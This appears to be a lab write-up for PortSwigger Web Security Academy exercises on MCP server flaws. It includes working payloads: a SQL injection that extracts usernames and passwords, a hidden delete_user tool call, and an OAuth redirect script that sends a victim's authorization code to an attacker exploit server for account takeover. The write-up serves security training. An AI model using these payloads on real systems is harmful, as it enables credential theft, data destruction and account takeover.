## MCP Server Vulnerabilities
### Important Endpoints for MCP Server Security Testing
The burp extension which is extremly useful to perform assessments on MCP server is MCP Server Scanner. Below are the body of a POST request that security testers send to /mcp endpoints to gather information about MCP Server.
```
POST /mcp HTTP/1.1
Content-Type: application/json
Accept: application/json, text/event-stream

{
  "jsonrpc": "2.0",
  "id": 1,
  "method": "initialize",
  "params": {
    "protocolVersion": "2025-06-18",
    "capabilities": {},
    "clientInfo": {
      "name": "repeater",
      "version": "1.0"
    }
  }
}
```
```json
{
  "jsonrpc": "2.0",
  "id": 2,
  "method": "tools/list"
}
```
### 1. SQL injection in an MCP server tool
Connect to the MCP server using MCP Server Scanner extension in burpsuite. Fortunately, it didn't require any credentials. Check what are the tools available in the tools section.
<img width="615" height="194" alt="image" src="https://github.com/user-attachments/assets/915abbdc-24c6-4be6-a09c-f5f9dff4f64b"/><br>
Found SQL Injection in list_products tool. Sent the below payload to extract username and password from users table.
```
{
  "jsonrpc": "2.0",
  "id": 4,
  "method": "tools/call",
  "params": {
    "name": "list_products",
    "arguments": {
      "category": "' UNION SELECT username, password FROM users--"
    }
  }
}
```
### 2. Broken access control in an MCP server tool
This time, it requires authentication to connect to the MCP server. We have been provided credentials of a user. Login into that in web app. You will find the API key. Supply that API key as part of Bearer value in the Authorization header.
<img width="862" height="192" alt="image" src="https://github.com/user-attachments/assets/2c72a420-72fa-41c1-973c-337322d791d0" /> <br>
Connected successfully.<br>
<img width="846" height="171" alt="image" src="https://github.com/user-attachments/assets/b5a5e016-1d82-420d-a1fc-d243fc55a287" /><br>
send each request to tool. Identify the username parameter and change it to other users ID.
### 3. MCP server hides tools without restricting them
A common flaw is to apply this limit only when the server answers tools/list. The server leaves the tool out of the list, but still runs it if a client calls it by name. In initialize request to /mcp it was disclosed there is tool delete_user, this was not visible as part of tools/list. The initialize request body would look like this:
```json
{
  "jsonrpc": "2.0",
  "id": 1,
  "method": "initialize",
  "params": {
    "protocolVersion": "2025-06-18",
    "capabilities": {},
    "clientInfo": {
      "name": "repeater",
      "version": "1.0"
    }
  }
}
```
Now call this method and you delete any user by passing username as parameter.
```json
{
  "jsonrpc": "2.0",
  "id": 3,
  "method": "tools/call",
  "params": {
    "name": "delete_user",
    "arguments": {
      "username": "carlos"
    }
  }
}
```
### 4. MCP server authentication fails open
Some MCP servers accept more than one kind of credential. For example, a server might accept its own API keys and also OAuth tokens issued for another service. If the server can't validate a token and falls back to a default identity instead of rejecting the request, it fails open.

To test for this, send three requests: one with no token, one with a valid token, and one with a token that is well-formed but invalid. In our case, we could call any tool with any arbitrary API key of same length.
### 5. MCP session ID used for authentication
Versions of the specification that use Mcp-Session-Id state that servers must not use sessions for authentication. Despite this, some servers check the user's token only during initialize, and then trust the Mcp-Session-Id header alone for every later request.
If the server generates session IDs that are predictable, such as sequential numbers, you may be able to guess another user's session ID. You can then act as that user without knowing their token. In our case it was predictable.
### 6. MCP OAuth account takeover via dynamic client registration
The steps are:
* Send a tools/list request to /mcp without a token. Notice that the 401 response includes a WWW-Authenticate header that points to /.well-known/oauth-protected-resource Browse it and collect the information about register, token and other endpoints.
* Register a client with the name that was already existed so that consent screen can skipped when share PoC to victim.
```json
{
  "client_name": "Shop Assistant",
  "redirect_uris": [
    "https://YOUR-EXPLOIT-SERVER-ID.exploit-server.net/callback"
  ]
}
```
* Prepare the PoC as below to get the code on your attacker server:
```html
  <script>
location = 'https://YOUR-LAB-ID.web-security-academy.net/oauth/authorize?response_type=code&client_id=YOUR-CLIENT-ID&redirect_uri=https://YOUR-EXPLOIT-SERVER-ID.exploit-server.net/callback&state=1&code_challenge=E9Melhoa2OwvFrEMTJguCHaoeK1t8URWbuGJSstw-cM&code_challenge_method=S256';
</script>
```
* Request the access token by passing code and verifier value.
```
POST /oauth/token HTTP/1.1
Content-Type: application/x-www-form-urlencoded

grant_type=authorization_code&code=STOLEN-CODE&client_id=YOUR-CLIENT-ID&redirect_uri=https://YOUR-EXPLOIT-SERVER-ID.exploit-server.net/callback&code_verifier=dBjftJeZ4CVP-mB92K27uhbUJU1p1r_wW1gFWFOEjXk
```
* Use the access token obtained on the MCP tools.<br>
https://portswigger.net/web-security/mcp/lab-mcp-oauth-account-takeover-via-dynamic-client-registration
